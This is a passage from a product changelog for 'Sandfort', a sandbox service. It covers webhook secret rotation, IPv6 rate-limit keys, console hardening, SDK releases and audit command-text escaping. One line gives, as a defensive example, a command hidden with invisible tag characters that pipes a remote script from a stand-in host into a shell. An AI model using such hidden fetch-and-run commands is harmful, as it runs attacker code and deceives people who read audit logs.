- B169 (TypeScript SDK, secrets shown once, not breaking). `withHiddenSecret` (`sdk/typescript/src/secret.ts`) only made the field non-enumerable, so `util.inspect(value, { showHidden: true })` and the `%o` format printed the secret of a created API key, a created webhook endpoint and a webhook rotate answer. The preview answer already used its masked view, and the new test only pins that. The object now carries a non-enumerable `nodejs.util.inspect.custom` that prints a copy of itself without the secret, with the same prototype and every other own property. A second secret hidden on the same object is dropped from that copy too. `util.inspect` with `customInspect: false` still prints a hidden secret, and the TypeScript README says so. The secret stays readable as a property, and a `KeyRotationError` no longer prints the secret of its `newKey` either, because `newKey` has the same view. The preview token keeps its own masked view. Tests: `sdk/typescript/tests/secrets-hidden.test.ts` replaces the case that expected `showHidden` to show the key with cases for `showHidden`, `%o`, `%O`, the rotate answer, `KeyRotationError` and the preview answer. Migration: none, code that read the secret as a property is unchanged, and code that relied on `showHidden` printing it must read the property instead.
- Documentation (B171, lane R118-C, docs only, nothing to migrate). `docs/connect-guide.md` and both SDK READMEs describe webhook secret rotation: `sandfort webhook rotate-secret`, the window (`expires_in_s` 0 to 604800, one day by default, 0 switches at once, a second rotation inside the window ends the old secret), `rotate_secret` and `rotateSecret`, the 409 `Conflict` on a lost race, and that the CLI refuses to rotate, before any request, unless `--json --show-secret` or `--discard-secret` is given. The guide audit action table gains the `webhook.secret_rotated` row. The TypeScript README no longer says that `showHidden` prints a secret. The pilot guide `marketing/pilot/beta-connect-guide.md` is left for after the hosted beta runs the route, as the board row says. Tests first: `tests/test_sdk_root_exports_b168.py`, `tests/test_mcp_snapshot_only_b172.py`, `tests/test_client_docs_r118.py`.
- B174 (sign-on exchange limiter keys an IPv6 client on its /64, lane R118-D, not yet released). `ExchangeRateLimitMiddleware` (`src/sandfort/api/middleware/rate_limit.py`) used the raw peer host as the bucket key, so an IPv6 client that rotated addresses inside its routed /64 got a fresh burst of 10 per address on `POST /v1/auth/sso/exchange`. It now takes the key from `peer_bucket_key`, which moved from `src/sandfort/api/routes/console.py` to the new `src/sandfort/api/peer_key.py` and is still importable from the console module. An IPv6 peer counts as its /64, an IPv4-mapped IPv6 peer as its IPv4 address, an IPv4 peer and a peer text that is not an address as themselves, and a request without a peer keeps the shared `unknown` bucket. BREAKING for a client that relies on one burst per IPv6 address inside a /64, which now shares one burst of 10 and 1 per second. Migration: none for IPv4 clients, and a deployment that signs many users on from one /64 should expect 429 `RATE_LIMITED` sooner and may spread the load or put its own limit at the edge. Tests first in `tests/test_exchange_rate_limit_ipv6_b174.py`.
- B173 (documentation only, lane R118-D). `docs/operations.md` "Web console" now says that the page bucket and the sign-on exchange bucket live in each api process, that behind a remote proxy not named in `SANDFORT_FORWARDED_ALLOW_IPS` all clients share the proxy's bucket, and that a missing peer keeps one shared bucket on purpose. No behavior change. The row stays open until the edge limit or the proxy setting is in place before `/console` is exposed.
- Review fix for lane R118-D (B174, not yet released). `peer_bucket_key` (`src/sandfort/api/peer_key.py`) now keys an IPv6 address that carries an IPv4 address on that IPv4 address: 6to4 (`2002::/16`), Teredo (`2001::/32`, the client address) and the NAT64 well-known prefix `64:ff9b::/96` join the IPv4-mapped case. Before this fix a /64 key put every IPv4 client behind a NAT64 translator into the single bucket `64:ff9b::/64`, so one client could empty the burst of 10 on `POST /v1/auth/sso/exchange` for all of them, and one 6to4 host got a burst per /64 subnet it used. An address in the local-use translation prefix `64:ff9b:1::/48` keeps its exact text, because the position of the IPv4 address depends on the prefix length the operator chose. Native IPv6 still counts as its /64 and IPv4 is unchanged. The key function is shared, so the `GET /console` bucket changes the same way for these prefixes. BREAKING for a client that connects from a 6to4 or Teredo address and relied on one burst per /64 subnet or per Teredo server, and for NAT64 clients, who now each have their own bucket instead of a shared one. Migration: none for native IPv6 and IPv4 clients, and a 6to4 host shares its bucket with its IPv4 address. The paragraph in `docs/operations.md` "Web console" now says that a unix socket peer has no address and uses the shared bucket, and lists the prefixes above. Tests first in `tests/test_exchange_rate_limit_ipv6_b174.py`.
- Docs, B180 and B145 (lane R118-E, documentation only, nothing to migrate, no code changed). `docs/audit-for-reviewers.md` and `docs/security.md` now say that a listing of the issue reports of a sandbox writes an `audit.read` row with `route` `issues`, besides a list and a verify, at most one per key and route per hour. The reviewer page adds that this listing needs `sandboxes:read`, so the audit-only key of a reviewer never writes it, and that the row does not name the sandbox (sources: `src/sandfort/api/routes/sandbox_issues.py`, `src/sandfort/services/audit_reads.py`, `docs/governance.md`). The draft notice about the beta terms (still a draft, nothing sent) now describes the second event `toolbox.process.execute.completed` or `toolbox.process.code_run.completed` with the exit code (B143) and the escaping of the stored command text (B146), and its drafting notes say both need the release that carries them. `docs/beta-terms.md` is not changed (B179 stays open). Tests first: `tests/test_reviewer_docs_r118.py` and new cases in `tests/test_notice_beta_terms_amendment_w1l12.py`.
- Review fixes for lane R118-E (documentation only, nothing to migrate, no code changed). The draft beta terms notice now states the backslash rule of the stored command text in full, as `docs/governance.md` does: a backslash is doubled when the next character is `x`, `u`, `U`, a backslash or an escaped character, so `\\` reads as one backslash (checked against `command_text` in `src/sandfort/services/exec_transcript_audit.py`, where `C:\Users\x` is stored as `C:\\Users\\x`). Its list of what leaves an `audit.read` event now names the listing of the issue reports of a sandbox, as the reviewer and security pages already do. `docs/beta-terms.md` is still not changed (B179 stays open). Tests first: the changed and new cases in `tests/test_notice_beta_terms_amendment_w1l12.py`.
- TypeScript SDK `@sandfort/sdk` 0.3.0 (release preparation, lane R118-F, nothing is published and no registry command was run). `sdk/typescript/package.json`, `package-lock.json` (both version fields) and `src/version.ts` move from 0.2.6 to 0.3.0, which is what `USER_AGENT` and `buildInfo()` now report. 0.2.6 stays the version published on npm until the tarball is released, so the published-version lines in `context/metrics-snapshot.md` and `context/positioning.md` are unchanged. The bump covers what main added since 0.2.6: `sandbox.issues` (B55), `verifyWebhook` (B79), `apiKeys.rotate` and `KeyRotationError` (B85), `webhooks.rotateSecret` (B78), `createSandbox({ snapshotOnly })` (B61 step 2), `SCOPES`, `sharedVolumeLabels`, `allowedHost`, `allowInsecureHttp` and the `expired` list status. `sdk/typescript/README.md` has a new section "Changes in 0.3.0" that lists the additions, the type level and warning changes, and the type level changes that break a TypeScript caller at compile time (`ApiKeyInfo` has the new required fields `sharedVolumeLabels` and `platformAdmin`, and `ApiKeyListStatus` includes `expired`) and the server answers marked BREAKING in rounds 115 to 117 that reach a TypeScript caller (the credentialed push and pull rules B87, B97b and B132, B73 and `egressTls`), each with its Migration line. Server changes of beta.94 and beta.95 (B74, B90, B98 and B130) were already in 0.2.6 era servers and are listed in a short note as not new. Two breaks that older texts tied to 0.3.0 are deferred and not made here: the free functions `verifyHead` and `verifyExport` still accept a call without `expectedOrgId` or `anyOrg: true` and warn with code `SANDFORT_UNBOUND_ORG`, and a client with a remote `http://` `baseUrl` is still built and warns. The warning text, the doc comments in `sdk/typescript/src/audit-org.ts`, `audit-head.ts`, `audit-export-verify.ts` and `client-options.ts`, `sdk/typescript/README.md`, `docs/governance.md` and `docs/audit-for-reviewers.md` now say a later minor release instead of 0.3.0. The README install steps name `sandfort-sdk-0.3.0.tgz`. Tests first: `tests/test_ts_sdk_version_r118.py` and `sdk/typescript/tests/version.test.ts` (version in `package.json`, both lock fields and `src/version.ts` agree and name 0.3.0, and the README section exists). The release checklist constants of `tests/test_ts_sdk_version.py` move to PUBLISHED 0.2.6 and EXPECTED 0.3.0, and `tests/test_package_metadata_g18.py` expects 0.3.0 in `package.json`.
- Internal, B193 (`scripts/check_lane.py`, tooling only, nothing to migrate). The secret rule no longer reports `site/docs/openapi.json` on every regeneration. For a modified or renamed file that is a known generated copy of the spec or whose base version is one line, the matched texts of the branch lines are compared with the matched texts of the base file and only a match that is not in the base is reported (the merge base for the net diff, the parent for each commit). A new file and every other file are scanned in full, and a real token added to the spec is still reported. Tests first in `tests/test_check_lane_generated.py`.

#### Round 117 (after tag v0.1.0-beta.96)
- B78 (webhook secret rotation, additive, not breaking). New route `POST /v1/webhooks/{endpoint_id}/rotate-secret` (`src/sandfort/api/routes/webhook_rotate.py`, the logic in `src/sandfort/services/webhook_rotation.py`). It makes a new `whsec_` secret, stores it sealed with `SANDFORT_WEBHOOK_SECRET_KEY` like create does, and returns it once in `secret` next to `previous_secret_expires_at`. The optional body `{"expires_in_s": N}` takes a whole number from 0 to 604800 (default 86400). A string, a boolean, a float, null or an unknown field is a 422. Until `previous_secret_expires_at` the dispatcher signs every attempt with both secrets, so `webhook-signature` carries two `v1` entries, the new secret's first. From that moment on only the new secret signs. `expires_in_s` 0 keeps no old secret. A rotation while a window is open replaces it: the secret in use becomes the previous one and the older one stops signing. The swap is a compare-and-swap on the secret the call read, so a rotation that loses a race answers 409 `CONFLICT` with reason `concurrent_update` and no secret. Like every webhook route it needs `webhooks:write`, answers 403 to a key with sandbox labels (one `request.denied` row, B70) and 404 for another org's endpoint. Each rotation writes one `webhook.secret_rotated` audit row with `expires_in_s`, `previous_secret_expires_at` and `replaced_window`, never a secret. GET and list still return no secret and do not show the window. The old secret is stored like the current one (sealed when the key is set) and stays in the row after its window, without signing, until the next rotation or the deletion of the endpoint. The exported spec has 95 operations on 73 paths (was 94 on 72), and `openapi/sandfort.v1.json` and `site/docs/openapi.json` are regenerated.
- Migration 0031 (`src/sandfort/migrations/versions/r0031_webhook_secret_rotation.py`) adds the nullable columns `previous_secret` and `previous_secret_expires_at` to `webhook_endpoints`, with no backfill. It follows the current head 0029, because 0030 stays reserved for B5 and does not exist yet. Downgrade drops both columns.
- B78, stored row. `update_endpoint` of the SQL repository no longer replaces a stored secret with another one. It only seals a plaintext secret (the lazy reseal of `PATCH`) and otherwise keeps the stored value, so the dispatcher, which writes the failure count from a copy read before an attempt, cannot put an old secret back after a rotation. `sign_headers` takes an optional `previous_secret` and `deliver` an optional sealed `previous_secret`.
- B78 clients. Python SDK: `client.webhooks.rotate_secret(endpoint_id, *, expires_in_s=None)` (sync and async) returns `RotatedSecret` (exported from `sandfort_sdk`) with `endpoint` (its `secret` hidden from every repr), `secret` and `previous_secret_expires_at`. A bad `expires_in_s` raises `ValueError` before any request, and an answer without a secret is an `InvalidResponseError`. TypeScript SDK: `client.webhooks.rotateSecret(endpointId, { expiresInS })` returns `RotatedWebhookSecret` `{ endpoint, secret, previousSecretExpiresAt }`. The new secret is typed `string` on the result and on `endpoint`, and it is non-enumerable on both, so `JSON.stringify`, `Object.keys` and `util.inspect` leave it out. The call takes the usual per-call options (`signal`, `timeoutMs` and the others), and a bad `expiresInS` throws `ValidationError` before any request. `RotatedWebhookSecret` and `RotateWebhookSecretOptions` are exported from the package entry. CLI: `sandfort webhook rotate-secret <endpoint-id> [--expires-in-s SECONDS] [--show-secret]` (new `cli/src/sandfort_cli/webhook_rotate_cmd.py`), which prints the new secret only with the global `--json` and `--show-secret`. The receiver verifiers (`verify_signature`, `verifyWebhook`) already accept any one matching `v1` entry, so they verify a window delivery with either secret unchanged. A receiver with its own verifier that compares the whole `webhook-signature` header with one computed entry must compare each space separated entry instead, which Standard Webhooks already requires. `docs/governance.md` "Replacing a webhook secret" now describes the rotate flow and keeps the two-endpoint recipe as the fallback. Tests first: `tests/test_webhook_rotate_b78.py`, `tests/test_webhook_rotate_dispatch_b78.py`, `tests/test_sdk_webhook_rotate_b78.py` and `sdk/typescript/tests/webhook-rotate.test.ts`.
- B61 step 2 (opt-in, additive, not breaking). `POST /v1/sandboxes` takes a new field `snapshot_only` (strict boolean, default `false`). With `true`, a `snapshot` value without the `snap_` prefix that matches no snapshot name visible to the key (a deleted snapshot, a mistyped name, or one outside a label scoped key) is answered with 404 `NOT_FOUND` ("snapshot NAME not found") at create. The refusal comes before any write, so no job, no sandbox row and no quota reservation is made, and the same name outside a label scope and an unknown name still look the same. A `snap_` id and a visible snapshot name behave as without the flag, and the flag has no effect when no `snapshot` is given. Without the flag (or with `false`) nothing changes: a name that matches no snapshot is still pulled as an image reference, as described on the `snapshot` field since round 109. A non-boolean value answers 422. Code: `src/sandfort/api/schemas/sandboxes.py` and `snapshot_field.py` (field and description), `src/sandfort/services/sandbox_commands.py` (`CreateSandboxCommand.snapshot_only`), `src/sandfort/services/sandbox_create_rules.py` (`_require_named_snapshot`), `src/sandfort/services/sandboxes.py` (called right after the name is resolved to an id), `src/sandfort/api/routes/sandboxes.py`.
- Clients for B61 step 2. Python SDK: `create_sandbox(..., snapshot_only=True)` on `Client` and `AsyncClient` sends `"snapshot_only": true`, and `False` or the default leaves the key out. TypeScript SDK: `createSandbox({ snapshot, snapshotOnly: true })` maps to `snapshot_only`. An unset option and an explicit `false` are both omitted, so an older server never sees the key, and a non-boolean value is refused with `ValidationError` before a request is made. `sdk/typescript/README.md` shows the option. CLI: `sandfort sandbox create --snapshot NAME --snapshot-only`. `docs/connect-guide.md` names the flag next to the image fallback note and the `SANDFORT_ALLOWED_REGISTRIES` advice. The exported `openapi/sandfort.v1.json` and the site copy `site/docs/openapi.json` (and its sha256 sidecar) were regenerated, the operation and path counts do not change. The MCP create tool does not pass the flag yet.
- Tests first for B61 step 2: `tests/test_snapshot_only_b61.py` (an unknown and a deleted name with the flag answer 404 and leave the sandbox, job and quota ledger tables unchanged, the same names without the flag keep the image fallback, a snapshot id and a visible name work with the flag, an unknown `snap_` id is still 404, five non-boolean values answer 422, the label scope case, and the published spec text), `tests/test_sdk_snapshot_only_b61.py` (Python SDK sync and async, and the CLI flag sent only when set) and `sdk/typescript/tests/snapshot-only.test.ts`. `sdk/typescript/tests/openapi-conformance.test.ts` now sets `snapshotOnly` in its full option set so the body keys keep matching the schema.
- Review fixes for B61 step 2. A create body that leaves `snapshot_only` at `false` now has the same idempotency hash as before the field existed, because `model_body_hash` leaves a field out of the hash while it holds its default when the request model lists it in `IDEMPOTENCY_OMIT_WHEN_DEFAULT` (`src/sandfort/services/idempotency.py`, `src/sandfort/api/schemas/sandboxes.py`). A create retried with the same `Idempotency-Key` and the same body across the upgrade is therefore still a replay, and a body that sets `snapshot_only` to `true` hashes differently from one that does not. The TypeScript SDK no longer sends `snapshot_only: false`, which a server older than round 117 refuses with 422. Tests: `tests/test_snapshot_only_b61_review.py` (the hash, the same key with the flag set answering 422, and the refusal making no job in jobs mode where a plain create does enqueue one) and `sdk/typescript/tests/snapshot-only.test.ts`.
- Added, B143 (an exec completion audit row for an organization listed in `SANDFORT_EXEC_TRANSCRIPT_ORG_IDS`, opt-in, off by default, additive, lane R117-B). The `toolbox.process.execute` and `toolbox.process.code_run` rows are written before the driver runs, so they cannot hold the exit code. For a listed organization a second row, `toolbox.process.execute.completed` or `toolbox.process.code_run.completed`, is now written after the call ended (the new `src/sandfort/api/routes/toolbox/process_audit.py`). It has the same request id, actor, target, ip and user agent as the first row, and the first row's id under `exec_audit_id`. Its `result` is `exited` with `exit_code` and `stop_reason`, `timed_out` or `client_disconnected` with `stop_reason` and no exit code, `failed` with the `status` and `error_code` the client was told and no exit code, or `cancelled` when the request itself was cancelled. A `failed` row has the outcome the error handler would give (`denied` or `error`, through `audit_outcome_for`), and it takes the place of that request's `request.denied` or `request.failed` row, so the refusal is recorded once. The row never holds stdout, stderr or command text. A replay of a keyed exec writes no completion row. The write is best effort: a failure is logged and the answer still goes out, because the command already ran. An organization that is not listed gets no new row, and its rows are unchanged. The helpers that build the first row moved from `process.py` into `process_audit.py`, and `process.py` keeps a thin `_started_sandbox` for the code-context routes. `docs/governance.md` (action table and the section "Exec command text") and `docs/audit-for-reviewers.md` say this. B1 is not released yet, so no deployment has a listed organization and nothing changes for any client.
- Changed, B146 (the stored command text escapes control and bidirectional characters, lane R117-B, not yet released, so nothing to migrate). Before this a listed organization's `command_text` kept such characters as sent, so a reader of the row could be shown text that displays differently from what ran (an ESC sequence, a carriage return, a right-to-left override). Now `command_text` writes a control character (U+0000 to U+001F except tab and newline, U+007F, U+0080 to U+009F) as `\xHH` and a bidirectional control (U+061C, U+200E, U+200F, U+202A to U+202E, U+2066 to U+2069) as `\uHHHH`, after the redaction and before the cut to 512 characters. A backslash is doubled only when the next character is `x`, `u`, a backslash or an escaped character, so ordinary text is stored as sent and the stored text decodes back to the redacted text. The cut never splits an escape, and `command_truncated` is true when the escaped text is longer than 512 characters. The digest under `command`, `args` or `code` is of the escaped, stored text. `docs/governance.md` describes the rule and drops the limit that said these characters stay in the text.
- Tests first for B143 and B146: `tests/test_exec_completion_b143.py` (a listed exec writes exactly the two rows with the same request id and actor, the exit code, no output, and a chain that verifies, exit code 0 is kept, an unlisted org gets one row for execute and code-run, a timeout and a client that left have no exit code, a `DriverTimeout` gives an `error` row with status 504 and no `request.failed` row, a `DriverConflict` gives a `denied` row, an unlisted driver error still writes `request.failed`, an OOM stop reason is kept, a keyed replay writes no second completion row, code-run gets its own row, a cancelled call records `cancelled` and is cancelled on, and a failed completion write still returns the answer) and `tests/test_exec_transcript_escape_b146.py` (ESC, NUL, CR, U+202E, U+2066, DEL, a C1 character and every bidirectional control are stored escaped and decode back, plain text with tabs, newlines, backslashes and non-ASCII letters is unchanged, a backslash before `x`, `u`, a backslash or an escaped character is doubled, the redaction markers still apply, `argv` is escaped after the shell join, and the cut keeps whole escapes).
- Fixed, review of lane R117-B (B143, B146, not yet released, so nothing to migrate). The stored command text now also escapes every format character (Unicode category Cf: the zero-width space U+200B, the word joiner U+2060, the byte order mark U+FEFF, the soft hyphen U+00AD and the tag characters U+E0001 to U+E007F, besides the bidirectional controls), the line and paragraph separators U+2028 and U+2029, and a lone surrogate. Before this fix a command written in tag characters was stored as characters most viewers do not show, so `echo hi` followed by a hidden `; curl x.io|sh` read as `echo hi`. A character up to U+FFFF becomes `\uHHHH` and one above it becomes `\UHHHHHHHH`, and a backslash before `U` is now doubled too. Tab and newline stay as sent on purpose, because a viewer shows them as the whitespace that ran. `docs/governance.md` gives the wider set and the decoding rule. New tests: `tests/test_exec_transcript_escape_b146.py` (U+2028, U+2029, U+200B, U+2060, U+FEFF, U+00AD, tag characters, a lone surrogate, a backslash before `U`, and no character of the escaped categories left raw across U+0000 to U+2FFF and the tag block) and `tests/test_exec_completion_shield_b143.py` (a cancel-scope cancellation, as at server shutdown, still commits the `cancelled` completion row, which needs the shielded write).
- Console hardening (lane R117-C, B149 and B152 to B157, the B3 console findings, nothing changes for the hosted beta because `/console` stays closed there). BREAKING for anything that loads `GET /console` in bulk: the page now has a limit per connection peer address, a token bucket of 30 back-to-back loads that refills 2 per second, and an empty bucket answers 429 `RATE_LIMITED` with `Retry-After` and the JSON error envelope instead of the page (B152, `src/sandfort/api/routes/console.py`, same limiter class as the sign-on exchange, switched off by `SANDFORT_RATE_LIMIT_ENABLED=false`, never keyed on a forwarded header). Migration: none for a person opening the page. A script or monitor that polls `/console` faster than 2 per second must slow down or use `/healthz`.
- Console page script (`src/sandfort/api/console_assets.py`, `console_audit.py`). B153: a 401 from any panel stops the timer, clears the key from page memory and the tables and says so in the status line, and a 403 on every panel does the same. B154: `refresh` remembers the key it started with and drops a late answer for another key or after a disconnect, and Connect empties the tables before the first request so one org's rows are never shown under the next key. B155: the three panels load with `Promise.allSettled`, each has its own status, a 403 empties and stops only that panel and a 500 or network error shows next to its panel only. B156: a Disconnect button clears the key, the key field, the tables, the chain check result and the timer. No idle timeout was added. Behaviour of the page after a refusal changes, so an operator who relied on the page retrying with the same key must paste the key again.
- B149: `tests/test_console_hardening_b149.py` pins every directive of the console policy by name (`default-src`, `script-src`, `style-src`, `connect-src`, `base-uri`, `form-action`, `frame-ancestors`), the shared nonce, `x-frame-options`, `x-robots-tag`, `x-content-type-options`, `referrer-policy` and `cache-control` on `/console`. `tests/test_console_assets_b153.py` runs the page script in node against a scripted fetch for B153 to B156. B157 (password manager prompt, no Trusted Types and no report address, unprocessed error text) is information only and is written down under "Web console" in `docs/operations.md` with the other limits of the page.
- Review fixes for lane R117-C (found by review, not by any deployment). The console script threw in a real browser on Connect, Disconnect and every refresh because the audit panel had no `audit-status` element and `setPanelStatus` wrote to it, so no request was sent and the key stayed in the field. The audit heading in `src/sandfort/api/console_audit.py` now carries the `audit-status` span, the node harness in `tests/test_console_assets_b153.py` returns null for any id the served page does not have, and a static test asserts that every panel has a `<name>-status` id. The limit on `GET /console` now keys an IPv6 peer on its /64 prefix and an IPv4-mapped address on its IPv4 address (`peer_bucket_key`), because a bucket per exact address gave a host with a routed /64 a fresh burst per request. `docs/operations.md` now says that behind a remote proxy with the default `SANDFORT_FORWARDED_ALLOW_IPS` of `127.0.0.1` one anonymous client can empty the shared bucket for all operators. The sign-on exchange limiter keys on the exact address and was not changed.
- Tests only, R117-D old test gaps (B147, B148, B150, B167, no behaviour change, nothing shipped, nothing for a client to migrate). B147: `tests/test_egress_policy_v2_read_unknown_b147.py` asks the fake v2 policy route about a sandbox id it does not know. The client answers an entry with `found` false and no rules, and admission refuses the sandbox with a 407 before any slot or dial. Marking every sandbox `found` in `tests/egress_policy_v2_support.py` passed every test of the v2 read family before and now fails all 3 of the new tests. B148: `tests/test_webhook_scan_cap_b148.py` patches `SCAN_BATCH` and `SCAN_CAP` small and pins the exact row at which the delivery scan stops and hands back its resume cursor, the full batch that ends exactly at the cap, and a scan that ends below the cap with no cursor. Changing `scanned >= SCAN_CAP` to `>` in `src/sandfort/api/routes/webhook_deliveries.py` still passed all 28 tests of `tests/test_webhook_api_detail_r60.py` and now fails 3 of the 4 new tests. B150: the `allowedHost` port of a git credential is at most five digits in both SDKs. `sdk/typescript/tests/git-allowed-host-port.test.ts` and `tests/test_sdk_git_allowed_host_port_b150.py` send ports such as `host:065535` (six digits, 65535 once the leading zeros are dropped) and expect a refusal before any request. Widening the pattern to `[0-9]{1,6}` or `[0-9]+` in `sdk/typescript/src/git.ts` or `sdk/python/src/sandfort_sdk/git.py` passed the earlier tests and now fails 5 of 6 and 4 of 5 of the new ones. Both SDKs already refused these ports, so the SDKs are unchanged. B167: the three fixed one second wall-clock checks in `tests/test_cli_r48.py` (the hostile shapes through `sanitise_text`, the 200000 character run, and the two userinfo patterns on the same shapes) now use `assert_linear_time` from `tests/linear_time_support.py`, and the output length asserts stay. The file no longer reads the wall clock. Review fix for B167: `sanitise_text` cuts its input to 2000 characters first, so a linear growth check on a long input and an eighth of it compared two identical cuts and could not fail. The two `sanitise_text` timing tests now assert bounded time past the cut (the full text takes at most twice the eighth, with the noise floor), and removing the cut, raising it to 200000 characters or letting it grow with the input each fail them. The userinfo pattern test keeps the linear check, because it has no cut. Review fix for B147: the test with a known and an unknown id now sends both in one request with `refresh_many` and asserts one request. Marking every sandbox `found` in the fake route fails it. B150 also adds `tests/test_sdk_git_allowed_host_port_b150.py`, a Python test file the lane plan did not list, because the row asks for the Python pattern too. B151 stays open: a rescan that adds about 5 percent at the small size is below what a CPU time ratio can see without flaking, and counting steps cannot see it either, because the rescans are few but each one reads the whole word.
- Client exports and repository hygiene (B163, B160, B158, client side, no server change, the OpenAPI spec is not touched). The TypeScript SDK entry point `sdk/typescript/src/index.ts` now re-exports `KeyRotationError` (a class) and the `RotateApiKeyOptions` type from `api-keys.ts`, so `import { KeyRotationError } from "@sandfort/sdk"` works and `instanceof` checks no longer need a deep import. This adds one name to the runtime export list pinned by `sdk/typescript/tests/scaffold.test.ts`. The Python side already exposes both error classes from `sandfort_sdk.api_keys`, and the root export of `KeyRotationError` and `DependantKeysWarning` in `sdk/python/src/sandfort_sdk/__init__.py` stays open under B163. `sandfort_cli/audit.py` now takes `REASONS` from `sandfort_cli.audit_verify_reasons`, where it is defined, so `mypy --strict cli/src/sandfort_cli/audit.py` no longer reports `does not explicitly export attribute "REASONS"`. `from sandfort_cli.audit import REASONS` still gives the same object. `sdk/typescript/node_modules` was committed as a symlink to an absolute path in the maintainer's checkout. It is removed from the index, and both `.gitignore` files now ignore `node_modules` without the trailing slash, so a symlink is ignored too. Nothing in `scripts/` or the TypeScript release flow refers to the link. Tests first: `sdk/typescript/tests/exports.test.ts` (both names import from the package entry, and the class is the one from `api-keys.ts`) and `tests/test_cli_exports_b160.py` (the `REASONS` object, the import source, a mypy run on `audit.py`, no tracked symlink under `sdk/typescript`, and `node_modules` ignored as a path that is not a directory).
- Review fixes for the client exports and repository hygiene lane (tests only, no code or behaviour change). The mypy test in `tests/test_cli_exports_b160.py` now also requires exit code 0 and the line `Success: no issues found`, so any other strict error in `sandfort_cli/audit.py` fails it, not only the `REASONS` error. A mutant that appended an untyped function to `audit.py` passed the old test and fails the new one. `sdk/typescript/tests/exports.test.ts` gains a runtime check that `RotateApiKeyOptions` is listed in the `export type` block from `./api-keys.js` in `src/index.ts`, because vitest strips types and only `tsc --noEmit` (run by `deploy/release-ts-sdk.sh`) caught a missing type export. Removing the name from `index.ts` fails the new case. The one-line edit to `sdk/typescript/tests/scaffold.test.ts` (the pinned runtime export list gets `KeyRotationError`) is outside the planned file list and is accepted by the integrator. Open and not part of this lane: `withHiddenSecret` in `sdk/typescript/src/secret.ts` only makes the key non-enumerable, so `util.inspect(value, { showHidden: true })` and `util.format("%o", value)` print the key of a `CreatedApiKey` and of `KeyRotationError.newKey`. Default `console.log`, `JSON.stringify` and `String(error)` stay clean, and the Python SDK hides the key in every repr. It needs its own backlog item.
- Documentation (B161, B81, lane R117-F, docs only, no behaviour change, nothing to migrate). `docs/connect-guide.md`, the pilot connect guide and `docs/operations.md` no longer say that the API key status filter takes only `active` and `revoked`. `GET /v1/api-keys?status=expired` returns the keys past their `expires_at` that are not revoked, a revoked key that has also expired counts as revoked, and `sandfort key list --status expired` and `list_api_keys(status="expired")` ask for the same subset (`src/sandfort/api/routes/api_keys.py`, `cli/src/sandfort_cli/keys.py`). The CLI line `sandfort key list --status expired` is in the guides.
- Documentation (B164, B85, lane R117-F, docs only, nothing to migrate). The pilot connect guide no longer says "There is no rotate call". It carries the paragraph "Rotate with one command" of `docs/connect-guide.md`: `sandfort key rotate`, `rotate_api_key` and `client.apiKeys.rotate`, what the new key inherits, the keys it refuses to rotate (the key that makes the call, a revoked or expired key and a platform-admin key), the exit 1 with the new secret when the revoke fails and `KeyRotationError`. Both guides now say that a CLI or SDK without the command or call predates it and that the steps by hand do the same. The key helper list in section 1 names `rotate_api_key` and `key rotate`, and the CLI line is in the key command block.
- Documentation (issue report commands, B55, lane R117-F, docs only, nothing to migrate). Both connect guides gain the section "Issue reports from a sandbox" with `sandfort sandbox report-issue` and `sandfort sandbox issues`, the Python `issues.report` and `issues.list`, the scopes (`sandboxes:write` to file, `sandboxes:read` to list), the 10 per sandbox and 30 per key hourly limits with the 429, the 24 hour duplicate answer, the best-effort redaction and the rule that a secret goes through `--detail-file`, not an argument (`src/sandfort/api/routes/sandbox_issues.py`, `cli/src/sandfort_cli/issues_cmd.py`, `docs/governance.md` "Issue reports").
- Documentation (B162, lane R117-F, docs only, nothing to migrate). `docs/governance.md` names the `issues` route of the `audit.read` row next to `list` and `verify`, in the audit section and in the action table. It says the row is per key and hour across all sandboxes, so it does not name the sandbox, and that issue reports are readable with `sandboxes:read` and by a key with `sandbox_labels` for the sandboxes inside its labels. The docstring of `src/sandfort/services/audit_reads.py` still names only `list` and `verify` and is left for a code lane.
- Documentation (B145, B1, lane R117-F, the notice stays a draft and nothing is sent). `marketing/pilot/notice-2026-12-beta-terms-amendment.md` no longer tells clients that the audit never keeps the command text. It says that an organisation whose operator turned on `SANDFORT_EXEC_TRANSCRIPT_ORG_IDS` at its request also has the redacted command text, cut to 512 characters, with `command_truncated` and `command_redacted`, that the digest then describes the stored text, that the event holds no exit code and no output, and that there is no API setting. The drafting notes flag that section 10 of `docs/beta-terms.md` still says "never the command text".
- Tests first for lane R117-F: `tests/test_client_docs_r117.py` (new, pins each new sentence in both guides, the runbook and `docs/governance.md`, and the removal of the false ones, the pilot guide tests skip when the private guide is absent) and new cases in `tests/test_notice_beta_terms_amendment_w1l12.py` (the opt-in command text sentences, the draft status line and the owner flag). Six manual mutants (a wrong status word, the old rotate sentence back, the route column cut back, the old command text sentence back, the runbook sentence broken and the wrong scope for filing) were each killed.
- B165 and B162 (issue reports, tests and docs, no behaviour change, nothing for a client to migrate). The round 116 note said the issue report limits (10 per sandbox and 30 per key in an hour) could both pass at the limit on SQLite. Reading the code shows they cannot: every SQLite transaction begins `BEGIN IMMEDIATE` (`src/sandfort/db/engine.py`) and holds the single writer lock from its first statement, so parallel reports queue and each counts the rows of the ones before it. On Postgres `latest_link` locks the org row first. No new lock and no migration were needed, so `src/sandfort/services/issue_reports.py` changes only its docstring and one comment. New `tests/test_issue_reports_concurrency_b165.py` pins it with parallel requests on a real SQLite file: 15 parallel reports for one sandbox store 10 rows and answer 5 times 429, 36 parallel reports of one key over 4 sandboxes store 30 rows and answer 6 times 429, 8 parallel identical reports store one row (one 201, seven 200), and two keys reporting in parallel on one sandbox never pass 10. A fifth test pins that a transaction runs `BEGIN IMMEDIATE` as its first statement. A docker-marked test on Postgres sends 11 parallel reports and expects 10 rows and one 429.
- B162 (docs only). A successful listing of `GET /v1/sandboxes/{sandbox_id}/issues` leaves an `audit.read` row with `route` `issues`. `docs/governance.md` (the audit read section, the event table and the "Issue reports" section) and the docstring of `src/sandfort/services/audit_reads.py` named only `list` and `verify`. They now name `issues`, say that issue reports are readable with `sandboxes:read` and by label-scoped keys for the sandboxes inside their labels, and say that the row is per key and hour across all sandboxes, so it does not name the sandbox. New `tests/test_issue_reports_read_rows_b162.py` pins the route value, the row details and the docs wording. Review fix: the sentence about 403 for a key with `sandbox_labels` now names the three `/v1/audit-events` routes (list, verify, export) and says the issues listing is not refused for such a key. The docstring of `src/sandfort/services/audit_reads.py` now says that list and verify write the row before the route reads the log, while the issues listing writes its row after a successful read, so a refused listing (404) leaves none. That docstring is the one file outside the lane's file list, and the B162 backlog row names it.
